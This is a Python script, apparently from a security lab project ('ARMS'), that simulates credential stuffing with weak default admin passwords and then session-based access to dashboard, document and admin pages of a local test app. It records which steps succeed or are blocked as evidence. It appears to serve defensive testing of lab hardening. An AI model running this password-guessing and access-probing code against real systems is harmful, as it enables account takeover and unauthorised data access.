"""
ARMS - Phase 3: Scenario 2 - Credential/Session Misuse Simulation
Ground-truth steps: 5
"""

import requests
import datetime
import json
import os
from pathlib import Path

BASE_URL = os.environ.get("ARMS_BASE_URL", "http://localhost:9090").rstrip("/")
LAB_MODE = os.environ.get("ARMS_LAB_MODE", "hardened").lower()
OUTPUT_DIR = Path(os.environ.get("ARMS_OUTPUT_DIR", f"outputs/{LAB_MODE}"))
GROUND_TRUTH_STEPS = 5
EVIDENCE = []


def log(step_id, action, result, detail, indicator=None):
    entry = {
        "step_id": step_id,
        "timestamp": datetime.datetime.now(datetime.timezone.utc).isoformat(),
        "action": action,
        "result": result,
        "detail": detail,
        "detected_indicator": indicator
    }
    EVIDENCE.append(entry)
    print(f"  [S2-{step_id:02d}] {action}: {result}")
    print(f"         {detail}")


def run():
    EVIDENCE.clear()
    print("=" * 60)
    print("  ARMS - Scenario 2: Credential/Session Misuse")
    print(f"  Target: {BASE_URL}")
    print("=" * 60)

    sess = requests.Session()

    # Step 1: Credential stuffing
    print("\n[Phase: Credential Stuffing]")
    creds = [
        ("admin", "admin"),
        ("admin", "password"),
        ("admin", "admin123"),
        ("admin", "123456"),
    ]
    found = False
    found_cred = None
    for u, p in creds:
        try:
            r = sess.post(
                f"{BASE_URL}/login",
                data={"username": u, "password": p},
                allow_redirects=False,
                timeout=5
            )
            if r.status_code == 302:
                found = True
                found_cred = (u, p)
                break
        except Exception:
            pass

    if found:
        log(1, "Credential stuffing", "SUCCESS",
            f"Valid credentials found: {found_cred[0]}:{found_cred[1]}",
            "POST /login - multiple attempts then success")
    else:
        log(1, "Credential stuffing", "BLOCKED",
            f"Tried {len(creds)} pairs - no login redirect was received",
            "POST /login - no successful authentication")

    # Step 2: Login with known credentials
    print("\n[Phase: Login with Stolen Credentials]")
    sess2 = requests.Session()
    try:
        r = sess2.post(
            f"{BASE_URL}/login",
            data={"username": "admin", "password": "admin123"},
            allow_redirects=False,
            timeout=5
        )
        if r.status_code == 302:
            log(2, "Login with valid credentials", "SUCCESS",
                f"HTTP {r.status_code} - login redirect and session cookie issued",
                f"POST /login {r.status_code} - session cookie issued")
        else:
            log(2, "Login with valid credentials", "BLOCKED",
                f"HTTP {r.status_code} - credentials rejected",
                f"POST /login {r.status_code}")
    except Exception as e:
        log(2, "Login with valid credentials", "FAILED", str(e))

    # Step 3: Access dashboard
    print("\n[Phase: Session Exploitation]")
    try:
        r = sess2.get(
            f"{BASE_URL}/dashboard",
            allow_redirects=False,
            timeout=5
        )
        if r.status_code == 200:
            log(3, "Dashboard access via stolen session", "SUCCESS",
                f"HTTP 200 - dashboard accessible",
                "GET /dashboard 200 - session valid")
        elif r.status_code == 302:
            log(3, "Dashboard access via stolen session", "BLOCKED",
                "HTTP 302 - redirected to login",
                "GET /dashboard 302")
        else:
            log(3, "Dashboard access via stolen session", "WARN",
                f"HTTP {r.status_code}")
    except Exception as e:
        log(3, "Dashboard access via stolen session", "FAILED", str(e))

    # Step 4: Access documents
    print("\n[Phase: Data Access via Session]")
    try:
        r = sess2.get(
            f"{BASE_URL}/documents",
            allow_redirects=False,
            timeout=5
        )
        if r.status_code == 200:
            log(4, "Document listing via stolen session", "SUCCESS",
                "HTTP 200 - document list returned",
                "GET /documents 200 - sensitive data exposed")
        elif r.status_code == 302:
            log(4, "Document listing via stolen session", "BLOCKED",
                "HTTP 302 - redirected to login",
                "GET /documents 302")
        else:
            log(4, "Document listing via stolen session", "WARN",
                f"HTTP {r.status_code}")
    except Exception as e:
        log(4, "Document listing via stolen session", "FAILED", str(e))

    # Step 5: Privilege escalation to admin
    print("\n[Phase: Privilege Escalation]")
    try:
        r = sess2.get(
            f"{BASE_URL}/admin",
            allow_redirects=False,
            timeout=5
        )
        if r.status_code == 200:
            log(5, "Admin panel via session", "SUCCESS",
                "HTTP 200 - admin panel accessible",
                "GET /admin 200 - privilege escalation succeeded")
        elif r.status_code == 403:
            log(5, "Admin panel via session", "BLOCKED",
                "HTTP 403 - role check enforced",
                "GET /admin 403 - RBAC working")
        else:
            log(5, "Admin panel via session", "WARN",
                f"HTTP {r.status_code}")
    except Exception as e:
        log(5, "Admin panel via session", "FAILED", str(e))

    # Save results
    succeeded = sum(1 for e in EVIDENCE if e["result"] == "SUCCESS")
    rate = round(succeeded / GROUND_TRUTH_STEPS * 100, 1)

    output = {
        "scenario": "S2 - Credential/Session Misuse",
        "run_timestamp": datetime.datetime.now(
            datetime.timezone.utc).isoformat(),
        "ground_truth_steps": GROUND_TRUTH_STEPS,
        "steps_succeeded": succeeded,
        "attack_success_rate_pct": rate,
        "evidence": EVIDENCE
    }

    OUTPUT_DIR.mkdir(parents=True, exist_ok=True)
    outfile = OUTPUT_DIR / "scenario2_evidence.json"
    with open(outfile, "w") as f:
        json.dump(output, f, indent=2)

    print("\n" + "=" * 60)
    print("  SCENARIO 2 COMPLETE")
    print(f"  Steps succeeded: {succeeded}/{GROUND_TRUTH_STEPS}")
    print(f"  Attack success rate: {rate}%")
    print(f"  Evidence saved to: {outfile}")
    print("=" * 60 + "\n")


if __name__ == "__main__":
    run()
